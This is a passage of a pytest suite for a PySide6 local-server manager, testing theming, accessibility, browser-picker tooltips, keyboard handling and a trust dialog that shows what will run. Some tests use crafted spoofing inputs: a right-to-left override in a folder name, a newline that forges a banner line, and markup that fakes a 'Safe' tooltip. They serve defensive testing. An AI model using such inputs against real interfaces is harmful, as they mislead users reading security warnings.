def test_follow_system_opens_the_palette_the_desktop_asks_for(qtbot, built) -> None:
    """At construction, not only on a later switch: a window restoring
    `follow-system` from settings.json is handed the id and the default
    palette, and must paint the resolved one before it is ever shown."""
    window = themed_window(qtbot, built, theme_id=FOLLOW_SYSTEM, dark=False)

    assert window._theme_id == FOLLOW_SYSTEM
    assert window._theme is THEMES["ledger"]
    for row in rows_of(window):
        assert row._theme is THEMES["ledger"], "the resolve did not reach the rows"


def test_a_high_contrast_desktop_opens_an_assistive_palette(qtbot, built) -> None:
    """The user story the item was filed for: someone who has already told
    their desktop they need contrast should not have to tell this app too."""
    window = themed_window(
        qtbot, built, theme_id=FOLLOW_SYSTEM, dark=True, high_contrast=True
    )

    assert window._theme is THEMES["highcontrast-dark"]
    assert window._theme.high_contrast


def test_follow_system_tracks_the_desktop_flipping_to_light(qtbot, built) -> None:
    """Driven through the slot rather than through Qt, because the offscreen
    platform IGNORES `QStyleHints.setColorScheme` — measured: the value stays
    `Unknown` and `colorSchemeChanged` never fires. So this asserts what the
    slot does; that the slot is CONNECTED is asserted separately below."""
    window = themed_window(qtbot, built, theme_id=FOLLOW_SYSTEM, dark=True)
    assert window._theme is THEMES["midnight"]

    window._read_dark = lambda: False
    window._on_color_scheme_changed()

    assert window._theme is THEMES["ledger"]
    assert window._theme_id == FOLLOW_SYSTEM, "the rule must survive the re-resolve"
    for row in rows_of(window):
        assert row._theme is THEMES["ledger"]


def test_the_desktop_flipping_does_not_rewrite_the_stored_theme(qtbot, built) -> None:
    """The stored id is `follow-system` before and after, so there is nothing
    to save. Saving anyway rewrote settings.json on every flip, and a file
    with one bad field put a "theme could not be saved" banner up each time."""
    saved: list[str] = []
    window = themed_window(
        qtbot, built, saved.append, theme_id=FOLLOW_SYSTEM, dark=True
    )

    window._read_dark = lambda: False
    window._on_color_scheme_changed()

    assert window._theme is THEMES["ledger"]
    assert saved == []


def test_the_desktop_signal_is_actually_connected_to_that_slot(qtbot, built) -> None:
    """The test above drives the slot directly, so on its own it would pass
    against a window that never subscribed to anything — the shape LWSM-1136
    shipped behind, where a mechanism was correct, tested, and called by
    nothing. This asserts the wiring instead of the behaviour."""
    window = themed_window(qtbot, built, theme_id=FOLLOW_SYSTEM, dark=True)
    hints = QApplication.instance().styleHints()

    window._read_dark = lambda: False
    hints.colorSchemeChanged.emit(Qt.ColorScheme.Light)

    assert window._theme is THEMES["ledger"]


def test_a_hand_picked_palette_ignores_the_desktop_changing(qtbot, built) -> None:
    """Choosing Midnight outright is a statement about the app, not about the
    desktop. Without the guard the re-resolve would overwrite it and there
    would be no way to keep a dark app on a light desktop."""
    window = themed_window(qtbot, built, dark=True)
    window._theme_actions["midnight"].trigger()

    window._read_dark = lambda: False
    window._on_color_scheme_changed()

    assert window._theme is THEMES["midnight"]
    assert window._theme_id == "midnight"


def test_a_hand_picked_palette_never_pays_for_the_contrast_read(qtbot, built) -> None:
    """`read_high_contrast` spawns `dbus-send` with a three-second bound, on
    the GUI thread. A user who picked a palette by hand must not wait on a
    question that cannot change their answer."""
    reads: list[int] = []
    window = themed_window(qtbot, built)
    window._read_high_contrast = lambda: reads.append(1) or False

    for name in ("midnight", "ledger", "highcontrast-dark"):
        window._theme_actions[name].trigger()

    assert reads == []


def test_the_contrast_preference_is_read_once_and_kept(qtbot, built) -> None:
    """Once per window, not once per resolve: the desktop flipping light/dark
    is free to track and this is not, so re-reading it here would put a
    three-second bound on the GUI thread every time dark mode toggled."""
    reads: list[int] = []
    window = themed_window(qtbot, built, theme_id=FOLLOW_SYSTEM, dark=True)
    window._high_contrast = None
    window._read_high_contrast = lambda: reads.append(1) or False

    for dark in (False, True, False):
        window._read_dark = lambda dark=dark: dark
        window._on_color_scheme_changed()

    assert len(reads) == 1


def test_a_contrast_read_that_timed_out_is_asked_once_more(
    qtbot, built, monkeypatch
) -> None:
    """A timeout is not "no preference" (review-code 2026-11-04 L10-M2).

    The settings portal is started on demand, and at login that start has
    measured 1.4 to 2.2 s here against a 3 s bound. Kept as False for the
    window's life, one slow start denied the high-contrast palette to the
    user who asked their desktop for it, for the whole session. The window
    asks once more shortly after, and only once: a resolution while that
    retry is pending must not put another three-second read on the GUI
    thread.
    """
    monkeypatch.setattr(mainwindow, "CONTRAST_RETRY_MS", 10, raising=False)
    answers = iter([None, True])
    reads: list[int] = []

    def read() -> bool | None:
        reads.append(1)
        return next(answers)

    window = themed_window(qtbot, built, theme_id=FOLLOW_SYSTEM, dark=True)
    window._high_contrast = None
    window._read_high_contrast = read

    window.set_theme(FOLLOW_SYSTEM, save=False)
    assert window._theme is THEMES["midnight"]
    window._on_color_scheme_changed()
    assert len(reads) == 1

    qtbot.waitUntil(lambda: window._theme is THEMES["highcontrast-dark"], timeout=2000)
    window._on_color_scheme_changed()
    assert len(reads) == 2


# --- LWSM-1253: the browser picker's width floor and its tooltip --------------


def test_the_browser_picker_clears_the_target_floor_with_nothing_installed(
    qtbot, built, tmp_path
) -> None:
    """The height took `MIN_TARGET_PX` and the width did not.

    No browser installed is the case that exposes it — and it is the REAL
    state on a machine with none, not a contrived one: `widest` is then 0 and
    the control is as wide as its arrow, around 20px, under the floor
    `design-accessibility.md` puts under everything clickable.
    """
    # `rescan_window` directly, NOT `browser_window`: that helper always
    # injects the full browser list, and its fifth positional is `saves`. A
    # first draft of this test passed one there and measured a window with
    # three browsers in it -- green, and about a state the test does not name.
    window, _ = rescan_window(
        qtbot,
        built,
        [record("a", 3000)],
        tmp_path,
        FakeScanResult(projects=()),
        browsers_available=(),
    )
    box = row_named(window, "a").browser_box

    assert box.count() == 1, "precondition: the default entry and nothing else"
    assert box.width() >= mainwindow.MIN_TARGET_PX
    assert box.height() >= mainwindow.MIN_TARGET_PX


def test_the_default_entry_fits_and_its_tooltip_names_it(
    qtbot, built, tmp_path
) -> None:
    """LWSM-1315: the default entry read "Default browser" inside a
    ten-character column and showed as "Default b" on every row. Widening the
    column would push the row's buttons out of the magnifier band, so the entry
    reads "Default" and the tooltip keeps the full words (user, 2026-09-25).
    Measured from the real text area, "Default" was cut too, so it reads "Auto"
    (L06-L1, user 2026-10-10)."""

    window, _ = browser_window(qtbot, built, tmp_path, [record("a", 3000)])
    box = row_named(window, "a").browser_box

    assert box.currentText() == "Auto"
    assert box.fontMetrics().horizontalAdvance(box.currentText()) <= browser_text_room(
        box
    ), "the default entry is cut"
    assert box.toolTip() == "Default browser"


def test_a_screen_reader_hears_which_project_a_browser_picker_is_for(
    qtbot, built, tmp_path
) -> None:
    """LWSM-1315: Qt's combo box reports its CURRENT TEXT as its accessible
    name and ignores `setAccessibleName` (measured 2026-09-25), so "Browser for
    a" never reached a screen reader and every row's picker announced only a
    browser name. The description is the field Qt passes through. Asserted on
    the accessibility interface, not the widget property, which is what let
    the dead name pass."""
    from PySide6.QtGui import QAccessible

    window, _ = browser_window(qtbot, built, tmp_path, [record("a", 3000)])
    box = row_named(window, "a").browser_box
    spoken = QAccessible.queryAccessibleInterface(box)

    assert spoken.text(QAccessible.Text.Description) == "Browser for a"


def test_a_browser_name_that_fits_carries_no_tooltip(qtbot, built, tmp_path) -> None:
    """Empty when it fits, `_elide_name`'s rule: a tooltip repeating what is
    already legible is noise. Asserted alongside the case above so neither can
    be satisfied by setting the tooltip unconditionally."""

    window, _ = browser_window(qtbot, built, tmp_path, [record("a", 3000)])
    box = row_named(window, "a").browser_box
    box.setCurrentIndex(box.findText("Brave"))

    assert box.fontMetrics().horizontalAdvance("Brave") <= browser_text_room(box), (
        "precondition: this one fits"
    )
    assert box.toolTip() == ""


def browser_text_room(box) -> int:
    """The width the combo draws its text in: its edit field, from the style.

    Not `width() - PM_ScrollBarExtent`: the frame and the style sheet's padding
    sit inside the box too, and measured 2026-10-10 a 60 px picker drew text in
    35 px (L06-L1)."""
    from PySide6.QtWidgets import QStyle, QStyleOptionComboBox

    option = QStyleOptionComboBox()
    box.initStyleOption(option)
    return (
        box.style()
        .subControlRect(
            QStyle.ComplexControl.CC_ComboBox,
            option,
            QStyle.SubControl.SC_ComboBoxEditField,
            box,
        )
        .width()
    )


def test_every_browser_name_under_the_cap_is_drawn_whole(
    qtbot, built, tmp_path
) -> None:
    """review-code 2026-10-08 L06-L1, widened on measuring it: the column was
    sized as names plus the arrow, so every entry — "Default" and "Firefox"
    included — was drawn cut off ("Firefo", rendered 2026-10-10) and none
    carried a tooltip, because the tooltip check made the same assumption."""
    window, _ = browser_window(qtbot, built, tmp_path, [record("a", 3000)])
    box = row_named(window, "a").browser_box
    room = browser_text_room(box)

    for index in range(box.count()):
        text = box.itemText(index)
        assert box.fontMetrics().horizontalAdvance(text) <= room, (
            f"{text!r} is cut: {box.fontMetrics().horizontalAdvance(text)} px "
            f"in {room} px"
        )


def test_a_browser_name_just_past_the_cap_carries_its_tooltip(
    qtbot, built, tmp_path
) -> None:
    """L06-L1's own case: a name a few pixels past the ten-character cap is cut
    by the edit field, while `width() - arrow` said it fitted, so it lost its
    tooltip (`design-accessibility.md` § Eliding)."""
    long_name = "x" * 10 + "i"
    window, _ = rescan_window(
        qtbot,
        built,
        [record("a", 3000)],
        tmp_path,
        FakeScanResult(projects=()),
        browsers_available=(Browser("long.desktop", long_name, ("/bin/l", "%u")),),
    )
    box = row_named(window, "a").browser_box
    box.setCurrentIndex(box.findText(long_name))
    assert box.fontMetrics().horizontalAdvance(long_name) > browser_text_room(box), (
        "precondition: the name is cut"
    )

    assert long_name in box.toolTip()


# --- LWSM-1297: a disabled control says why ----------------------------------


def running_row(*, managed: bool):
    """A running project, ours or a stranger's — the only difference that matters."""
    from lwsm.controller import RowView

    return RowView(
        path=Path("/srv/a"),
        name="a",
        effective_port=5005,
        status=ProjectStatus.RUNNING,
        managed=managed,
    )


def test_a_direction_override_in_a_name_cannot_reverse_the_warning(qtbot) -> None:
    """LWSM-1469: a folder name ending in U+202E reversed every word drawn after
    it, so the foreign-server warning a screen shows read backwards. Laid out
    with `QTextLayout`, the renderer Qt draws with, rather than inferred from
    the string."""
    from PySide6.QtGui import QTextLayout

    from lwsm.controller import RowView

    row = ProjectRow(
        RowView(
            path=Path("/srv/a"),
            name="evil‮",
            effective_port=5005,
            status=ProjectStatus.RUNNING,
            managed=False,
        ),
        Theme.default(),
    )
    qtbot.addWidget(row)
    text = row.stop_button.accessibleDescription()
    tail = "did not start it"
    assert tail in text, "precondition: the warning names whose server it is"

    layout = QTextLayout(text, row.font())
    layout.beginLayout()
    line = layout.createLine()
    line.setLineWidth(100_000)
    layout.endLayout()
    start = text.index(tail)
    xs = [line.cursorToX(start + k)[0] for k in range(len(tail) + 1)]

    assert xs == sorted(xs), f"the warning is drawn reversed: {text!r}"


@pytest.mark.parametrize(
    "button_name", ["open_button", "stop_button", "restart_button"]
)
def test_a_control_acting_on_a_foreign_server_says_so(qtbot, button_name) -> None:
    """A running project this manager did not start offers three dead buttons.

    Reported live 2026-09-06: two running projects "did nothing when I clicked
    Open". Diagnosed from `app.log` — the supervisor had started neither, so
    `row.managed` was False and the button was disabled, and Qt swallows a click
    on a disabled widget in silence.

    The GATE is gone since LWSM-1012: these servers are manageable, and the
    tooltip now says whose they are rather than why nothing happens. The
    sentence it must carry is unchanged, which is why this test survived the
    change with one assertion flipped.

    Asserted on all three buttons, not on Open alone — one cause, and fixing
    one copy of it is what `CLAUDE.md` records going wrong repeatedly.
    """
    row = ProjectRow(running_row(managed=False), Theme.default())
    qtbot.addWidget(row)
    button = getattr(row, button_name)

    assert button.isEnabled(), (
        "precondition: a foreign server is manageable since LWSM-1012"
    )
    tip = button.toolTip()
    assert tip, f"{button_name} says nothing about acting on a stranger's server"
    assert "did not start" in tip, (
        f"{button_name}'s tooltip does not say whose server this is: {tip!r}"
    )


@pytest.mark.parametrize(
    "act",
    [
        lambda w, p: w._report_done(p, "start"),
        lambda w, p: w._open_project(p),
        lambda w, p: w.set_project_hidden(p, True),
        lambda w, p: w.set_project_health_check(p, True),
        lambda w, p: w.set_project_browser(p, "firefox.desktop"),
        # LWSM-1470: "%1 checks %2" took the record's name raw.
        lambda w, p: (
            setattr(w, "_ask_health_page", lambda *_a: "/up"),
            w.change_health_page(p),
        ),
        lambda w, p: w._ask_to_trust(p, types.SimpleNamespace(resolved=None, argv=())),
        lambda w, p: (
            setattr(w, "_confirm", lambda *_a: False),
            w._ask_to_trust(p, types.SimpleNamespace(resolved=p / "start.sh", argv=())),
        ),
    ],
    ids=[
        "done",
        "no port",
        "hidden",
        "health",
        "browser",
        "health page",
        "no launcher",
        "declined",
    ],
)
def test_a_project_name_reaches_the_banner_through_display_text(
    qtbot, built, tmp_path, act
) -> None:
    """review-code 2026-10-08 L07-L1: these banners took the raw directory or
    record name, where their siblings use `display_text` — `projects.json` is
    hand-editable and a directory name may hold a newline, which split the
    banner into a forged second line."""
    forged = "evil\nAll projects saved"
    window, _ = browser_window(qtbot, built, tmp_path, [record(forged, None)])
    path = Path(f"/srv/{forged}")

    act(window, path)

    message = message_of(window)
    assert message, "precondition: the action reported something"
    assert "\n" not in message, f"a raw name reached the banner: {message!r}"
    assert "\ufffd" in message, message


def test_a_verb_with_no_sentence_never_reaches_the_banner(
    qtbot, built, tmp_path, caplog
) -> None:
    """LWSM-1472: the fallback filled "%1: %2 finished" with the internal verb,
    a word no translator can reach. Only start, stop and restart arrive today,
    so this drives the fallback directly."""
    window, _ = browser_window(qtbot, built, tmp_path, [record("web", None)])

    with caplog.at_level(logging.WARNING, logger="lwsm.mainwindow"):
        window._report_done(Path("/srv/web"), "daemon-reload")

    message = message_of(window)
    assert "web" in message, message
    assert "daemon-reload" not in message, message
    assert "daemon-reload" in caplog.text, "the unknown verb left no log record"


def test_a_disabled_restart_promises_nothing(qtbot) -> None:
    """review-code 2026-10-08 L06-L2: on a foreign server we hold no child for,
    Restart is disabled (nothing of ours would start in its place), yet it
    carried "You will be shown what is holding the port before anything
    happens" — a screen reader promised an action the button cannot take.
    Stop, still live, keeps the sentence.
    """
    from lwsm.controller import RowView

    row = ProjectRow(
        RowView(
            path=Path("/srv/a"),
            name="a",
            effective_port=5005,
            status=ProjectStatus.RUNNING_FOREIGN,
            managed=False,
        ),
        Theme.default(),
    )
    qtbot.addWidget(row)

    assert not row.restart_button.isEnabled(), "precondition: Restart is off"
    assert row.restart_button.toolTip() == ""
    assert row.restart_button.accessibleDescription() == ""
    assert "did not start" in row.stop_button.accessibleDescription()


# --- LWSM-1295: our own server while the socket table cannot be read ---------


class OutageProbe(FakeProbe):
    """`FakeProbe` that fails every snapshot once `down` is set."""

    down = False

    def snapshot(self, sockets: Collection[str] = ()) -> PortSnapshot:
        if self.down:
            raise ProbeError("socket table unavailable")
        return super().snapshot(sockets)


def outage_window(qtbot, built, asked: list) -> MainWindow:
    """One server this manager started, after the socket table became unreadable.

    The first poll sees our child holding the port; the second fails, which
    drops `managed` (LWSM-1231) while the status stays `running` (INV-4b).
    """
    probe = OutageProbe(5005)
    window = opening_window(
        qtbot,
        built,
        [record("ours", 5005)],
        probe,
        [],
        disclose=lambda path, holder: asked.append(path) or True,
    )
    probe.down = True
    controller = window._controller
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    view = controller.rows()[0]
    assert view.status is ProjectStatus.RUNNING and not view.managed, (
        "precondition: the outage held the status and dropped ownership"
    )
    return window


@pytest.mark.parametrize("button_name", ["stop_button", "restart_button"])
def test_our_own_server_is_stopped_without_a_disclosure_during_an_outage(
    qtbot, built, button_name
) -> None:
    """Stop and Restart act on our own child whenever the supervisor holds one
    (`ProjectController.stop_project`), so the stranger's-server disclosure
    has nothing to disclose. During an outage it fired anyway, describing a
    holder it could not name, on a server this app started (LWSM-1295).

    Open is the control in the same row that must still ask: it needs to know
    who holds the PORT, which only the socket table answers (ADR-0004). It is
    asserted here so a fix that drops the dialog everywhere fails this test.

    Dies on `_may_act_on` ignoring `RowView.supervised`.
    """
    asked: list = []
    window = outage_window(qtbot, built, asked)
    controller = window._controller
    calls: list = []
    controller.stop_project = lambda path, **kw: calls.append(path)
    controller.restart_project = lambda path, **kw: calls.append(path)
    row = rows_of(window)[0]

    getattr(row, button_name).click()

    assert asked == [], f"{button_name} disclosed a server this manager started"
    assert calls == [Path("/srv/ours")]

    row.open_button.click()
    assert asked == [Path("/srv/ours")], (
        "Open went ahead without knowing who holds the port"
    )


def test_our_own_server_is_not_called_a_strangers_during_an_outage(
    qtbot, built
) -> None:
    """The tooltip said "this manager did not start it" on every control of a
    server it did start, once an outage dropped `managed` (LWSM-1295).

    Stop and Restart say nothing, as on any server of ours. Open still warns,
    because it still asks, but with a sentence that is true.

    Dies on the tooltip reading `managed` alone.
    """
    window = outage_window(qtbot, built, [])
    row = rows_of(window)[0]

    assert row.stop_button.toolTip() == ""
    assert row.restart_button.toolTip() == ""
    tip = row.open_button.toolTip()
    assert tip, "Open asks before acting, so it should say so"
    assert "did not start" not in tip, f"Open's tooltip is untrue: {tip!r}"


@pytest.mark.parametrize("child_name", ["open_button", "restart_button", "browser_box"])
def test_enter_on_a_row_child_does_not_stop_the_project(qtbot, child_name) -> None:
    """review-code 2026-10-01 L1-H1: Enter on a child that ignores it must not
    reach the row's own Enter handler, which clicks Start or Stop.

    A `QPushButton` outside a dialog ignores Return unless `autoDefault` is
    set, and a non-editable `QComboBox` ignores it too, so the key propagates
    to `ProjectRow.keyPressEvent`. A keyboard user pressing Enter on "Open" or
    on the browser picker would stop their own server.
    """
    row = ProjectRow(running_row(managed=True), Theme.default())
    qtbot.addWidget(row)
    row.show()
    child = getattr(row, child_name)
    stops: list[bool] = []
    row.stop_button.clicked.connect(lambda: stops.append(True))
    assert row.stop_button.isEnabled(), "precondition: Stop is live"

    child.setFocus()
    qtbot.keyClick(child, Qt.Key.Key_Return)

    assert not stops, f"Enter on {child_name} stopped the project"


def test_enter_on_the_focused_row_still_stops_it(qtbot) -> None:
    """The guard above must not cost the row its own Enter: with a child
    focused first and the row focused after, Enter on the row still acts.
    """
    row = ProjectRow(running_row(managed=True), Theme.default())
    qtbot.addWidget(row)
    row.show()
    stops: list[bool] = []
    row.stop_button.clicked.connect(lambda: stops.append(True))

    row.open_button.setFocus()
    row.setFocus()
    qtbot.keyClick(row, Qt.Key.Key_Return)

    assert stops, "Enter on the focused row no longer stops it"


def test_enter_does_not_cancel_a_start_of_our_own(qtbot) -> None:
    """review-code 2026-10-08 L06-M1: Stop is live while our own child starts
    (LWSM-1372), so Enter clicked it — a second press, or key auto-repeat,
    cancelled the start the first press made. Enter does nothing mid-start;
    the Stop button still cancels a slow start for a user who means it.
    """
    from lwsm.controller import RowView

    row = ProjectRow(
        RowView(
            path=Path("/srv/a"),
            name="a",
            effective_port=5005,
            status=ProjectStatus.STARTING,
            supervised=True,
        ),
        Theme.default(),
    )
    qtbot.addWidget(row)
    row.show()
    stops: list[bool] = []
    row.stop_button.clicked.connect(lambda: stops.append(True))
    assert row.stop_button.isEnabled(), "precondition: Stop cancels a slow start"

    row.setFocus()
    qtbot.keyClick(row, Qt.Key.Key_Return)

    assert not stops, "Enter cancelled a start in progress"


def tooltip_text(tip: str) -> str:
    """What a tooltip DISPLAYS: `QToolTip` renders rich text whenever
    `Qt.mightBeRichText` says so, and plain text otherwise."""
    from PySide6.QtGui import Qt as GuiQt
    from PySide6.QtGui import QTextDocumentFragment

    if GuiQt.mightBeRichText(tip):
        return QTextDocumentFragment.fromHtml(tip).toPlainText()
    return tip


def test_a_name_holding_markup_is_shown_literally_in_the_tooltip(qtbot) -> None:
    """review-code 2026-10-01: the cells are `PlainText` so a project named with
    markup is not rendered as it, and the tooltips undid that. This one is the
    tooltip that explains a trust decision, so a name like `<b>x</b>` could
    restyle it or forge a sentence inside it. The name must read back as typed.
    """
    from lwsm.controller import RowView

    name = "<i>x</i> Safe: started by you"
    row = ProjectRow(
        RowView(
            path=Path("/srv/a"),
            name=name,
            effective_port=5005,
            status=ProjectStatus.RUNNING,
            managed=False,
        ),
        Theme.default(),
    )
    qtbot.addWidget(row)

    assert tooltip_text(row.open_button.toolTip()).startswith(name), (
        "the project name was rendered as markup rather than shown as typed"
    )


@pytest.mark.parametrize(
    "button_name", ["open_button", "stop_button", "restart_button"]
)
def test_an_enabled_control_does_not_claim_to_be_disabled(qtbot, button_name) -> None:
    """The explanation belongs to the disabled state alone.

    Its own test rather than a second assertion above, because the failure it
    catches is a tooltip set once and never cleared — which leaves a working
    button telling the user it cannot be used.
    """
    row = ProjectRow(running_row(managed=True), Theme.default())
    qtbot.addWidget(row)
    button = getattr(row, button_name)

    assert button.isEnabled(), "precondition: ours and running"
    assert "did not start" not in button.toolTip()


def test_centre_on_screen_asks_kwin_for_the_usable_area(qtbot, built) -> None:
    """Centring must reach the compositor as a CENTRING request, not a position.

    The seam is what this asserts, because the difference is invisible in the
    rectangle: `centre_on_screen` computes a spot either way, and on Wayland
    that spot is centred on the whole screen — `availableGeometry()` there
    reports no work area (measured 2026-09-06, 3840x2160 against xcb's
    3840x2114). Only the flag tells `place_window` to let KWin decide.

    Restoring a remembered position must NOT carry it, or an absolute
    coordinate the user chose would be re-centred away.
    """
    flags: list[object] = []

    def spy(target, **kwargs):
        flags.append(kwargs.get("centre"))
        return target

    window = geometry_window(qtbot, built, two_rows(), place=spy)
    flags.clear()

    window.centre_on_screen()

    assert flags == [True], f"centring did not ask KWin to place it: {flags}"


def test_a_browser_whose_entry_could_not_be_read_is_not_called_uninstalled(
    qtbot, built, tmp_path
) -> None:
    """Two routes reach `by_id` returning None, and they need different words.

    The browser may be absent, or it may be installed with a desktop entry
    this app could not parse. Both fall back to the default, and the second
    was being told "not installed" — sending the user to reinstall something
    that is already there (LWSM-1250).

    Driven through the `refused` set the scan now carries, which is the only
    thing that distinguishes them at the point the message is written.
    """
    opened: list = []
    window, controller = rescan_window(
        qtbot,
        built,
        [with_browser("a", 3000, "broken.desktop")],
        tmp_path,
        FakeScanResult(projects=()),
        browsers_available=BROWSERS,
        browsers_refused=frozenset({"broken.desktop"}),
    )
    window._open_url = lambda url: opened.append(url.toString()) or True

    window._open_project(controller.records()[0].path)

    message = message_of(window)
    assert opened == ["http://localhost:3000/"], "it must still open"
    assert "not installed" not in message, message
    assert "could not be read" in message


def test_a_browser_the_cut_short_scan_never_reached_is_not_called_uninstalled(
    qtbot, built, tmp_path
) -> None:
    """A third route to `by_id` returning None (LWSM-1340).

    The browser scan stops at its time budget or entry cap, and an id it never
    reached is not evidence the browser is gone. Saying "not installed" there
    sends the user to reinstall something that may well be on the machine.
    """
    opened: list = []
    window, controller = rescan_window(
        qtbot,
        built,
        [with_browser("a", 3000, "unreached.desktop")],
        tmp_path,
        FakeScanResult(projects=()),
        browsers_available=BROWSERS,
        browsers_complete=False,
    )
    window._open_url = lambda url: opened.append(url.toString()) or True

    window._open_project(controller.records()[0].path)

    message = message_of(window)
    assert opened == ["http://localhost:3000/"], "it must still open"
    assert "not installed" not in message, message
    assert "cut short" in message, message


# --- LWSM-1261: the trust dialog must show what will actually run -------------


class Refusal:
    """A `LauncherUntrusted`-shaped refusal, carrying what the dialog reads."""

    def __init__(
        self,
        resolved=None,
        argv=(),
        fingerprint="fp",
        npm_shown=(),
        port=None,
        compose_files=(),
        changed=False,
    ) -> None:
        self.changed = changed
        self.compose_files = compose_files
        self.port = port
        self.resolved = resolved
        self.argv = argv
        self.fingerprint = fingerprint
        self.npm_shown = npm_shown


def trust_window(qtbot, built, confirm):
    """A window whose trust dialog is a spy.

    No window test exercised this path before LWSM-1261, which is the reason a
    dialog that renders nothing survived every gate.
    """
    controller = ProjectController(
        [record("a", 5005)], FakeProbe(), ManagingSupervisor([])
    )
    built.append(controller)
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        confirm=confirm,
        disclose=lambda path, holder: True,
    )
    qtbot.addWidget(window)
    return window, controller


def test_the_trust_dialog_shows_a_long_argument_whole(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1613 (review row 13.1). ADR-0003 asks for the exact argv, and
    `quoted` cut each argument at 120 characters. An `npm run` script name
    comes from a scanned `package.json`, so its tail could differ unseen
    from what the yes was bound to.

    Dies on clipping."""
    window, _ = window_for(qtbot, built, [record("a", 3000)], FakeProbe())
    name = "build-" + "x" * 200 + "-and-deploy"

    text = trust_text(
        window,
        monkeypatch,
        Path("/srv/a"),
        "/srv/a/package.json",
        ("npm", "run", name),
    )

    assert repr(name) in text


def test_the_trust_dialog_quotes_each_argument(qtbot, built, monkeypatch) -> None:
    """ADR-0003: the confirmation is security theatre unless it shows what runs.

    `" ".join(argv)` renders `["./s.sh", "a b"]` and `["./s.sh", "a", "b"]`
    identically, in the one dialog whose whole job is not misrepresenting a
    command (LWSM-1282). `configfile.quoted` is already this project's answer
    for an attacker-editable value reaching the UI, and applying it per argument
    keeps the two apart.
    """
    window, _ = window_for(qtbot, built, [record("a", 3000)], FakeProbe())
    shown = (Path("/srv/a"), "/srv/a/s.sh")

    one = trust_text(window, monkeypatch, *shown, ("./s.sh", "a b"))
    two = trust_text(window, monkeypatch, *shown, ("./s.sh", "a", "b"))

    assert one != two, (
        "one argument containing a space renders identically to two arguments; "
        "the dialog cannot be trusted to show what will actually run"
    )


def test_the_jump_shortcut_works_where_digits_are_shifted(qtbot, built) -> None:
    """AZERTY and several QWERTZ layouts put the digits on the shifted row.

    The shortcut required `NoModifier`, so `Key_1` arriving with
    `ShiftModifier` — which is how those layouts deliver a 1 — never matched and
    the feature was silently unavailable to those users (LWSM-1282). Tab still
    reaches every row, so it was never a `§ 2.1.1` failure; it was a feature
    that did not exist for them.

    Matching `event.text()` is right on every layout without enumerating any,
    which is why the fix is not a list of modifiers per keyboard.
    """
    window, _ = window_for(
        qtbot, built, [record("a", 3000), record("b", 3001)], FakeProbe()
    )
    with qtbot.waitExposed(window):
        window.show()

    qtbot.keyClick(window, Qt.Key.Key_2, Qt.KeyboardModifier.ShiftModifier)

    assert rows_of(window)[1].hasFocus(), (
        "a shifted digit did not reach the jump shortcut, so the feature is "
        "unavailable on any layout whose digits are shifted"
    )


def test_a_jump_key_with_control_held_is_left_alone(qtbot, built) -> None:
    """The counterpart, or the fix above reads as accepting every modifier.

    Ctrl and Alt are real shortcut space and Qt does hand `text()` back for some
    of those combinations, so allowing Shift must not mean allowing everything.
    Without this the fix could be "match the character, ignore modifiers", which
    would take Ctrl+1 away from anything that wanted it.
    """
    window, _ = window_for(
        qtbot, built, [record("a", 3000), record("b", 3001)], FakeProbe()
    )
    with qtbot.waitExposed(window):
        window.show()
    window._filter.clearFocus()

    qtbot.keyClick(window, Qt.Key.Key_2, Qt.KeyboardModifier.ControlModifier)

    assert not rows_of(window)[1].hasFocus(), "Ctrl+2 was swallowed by the jump"


def test_hiding_a_project_applies_without_a_rescan_context(qtbot, built) -> None:
    """A window with no rescan context changed nothing and reported success.

    `_write_records` returned at `if self._rescan is None` — BEFORE
    `set_records` — so hiding a project or choosing its browser was a no-op that
    handed back the success message anyway (LWSM-1282). Only the SAVE needs the
    registry file (`ProjectsFile` since LWSM-1358); the in-memory update never
    did.

    Same family as LWSM-1136 and the `semgrep` note in CLAUDE.md: a mechanism
    that did nothing is indistinguishable from one that found nothing to do.
    """
    records = [record("a", 3000), record("b", 3001)]
    window, controller = window_for(qtbot, built, records, FakeProbe())
    assert window._rescan is None, "this fixture must have no rescan context"

    window.set_project_hidden(records[0].path, True)

    assert [r.hidden for r in controller.records()] == [True, False], (
        "the hide was reported as done and never reached the controller"
    )


def test_the_trust_dialog_shows_the_launcher_when_the_argv_is_empty(
    qtbot, built
) -> None:
    """ADR-0003: "the confirmation is not security theatre only if it shows what
    will actually run".

    `str(resolved or argv[0] if argv else "")` parses as
    `(resolved or argv[0]) if argv else ""`, because a conditional expression
    binds looser than `or` — so an empty argv discards a resolved path the app
    already knows and the dialog reads "This will execute:" followed by nothing.
    """
    shown: list = []
    window, _ = trust_window(
        qtbot,
        built,
        lambda p, resolved, argv, npm_shown, port, *_: shown.append(resolved) or False,
    )

    window._ask_to_trust(Path("/srv/a"), Refusal(resolved=Path("/srv/a/start.sh")))

    assert shown == ["/srv/a/start.sh"], (
        "the dialog discarded a launcher path the app already had"
    )


def test_the_trust_prompt_is_handed_the_npm_material(qtbot, built) -> None:
    """LWSM-1365: `_ask_to_trust` passes the refusal's scripts to the dialog."""
    shown: list = []
    window, _ = trust_window(
        qtbot,
        built,
        lambda p, resolved, argv, npm_shown, port, *_: shown.append(npm_shown) or False,
    )
    material = (("dev", "vite"),)

    window._ask_to_trust(
        Path("/srv/a"), Refusal(argv=("npm", "run", "dev"), npm_shown=material)
    )

    assert shown == [material]


def test_the_trust_prompt_is_handed_the_users_port(qtbot, built) -> None:
    """LWSM-1628 § 4.1, for Start, Restart and every retry: all raise it here."""
    shown: list = []
    window, _ = trust_window(
        qtbot,
        built,
        lambda p, resolved, argv, npm_shown, port, *_: shown.append(port) or False,
    )

    window._ask_to_trust(
        Path("/srv/a"), Refusal(argv=("php", "-S", "localhost:8080"), port=8123)
    )

    assert shown == [8123]


def test_the_trust_question_says_whether_what_runs_has_changed(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1636. It said "has not been run from here before" of a project the
    user had already said yes to. From the refusal to the words, both ways."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    path = Path("/srv/a")

    def asked(changed: bool) -> str:
        refusal = Refusal(resolved=path / "s.sh", argv=("./s.sh",), changed=changed)
        dialog = asked_dialog(
            monkeypatch, lambda: window._ask_to_trust(path, refusal) is not None
        )
        return dialog.heading.text()

    assert "has changed since you last said yes" in asked(True)
    assert "changed" not in asked(False)


def test_what_will_run_comes_before_the_project_in_a_question(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1636. A long folder name came first and pushed the command down.
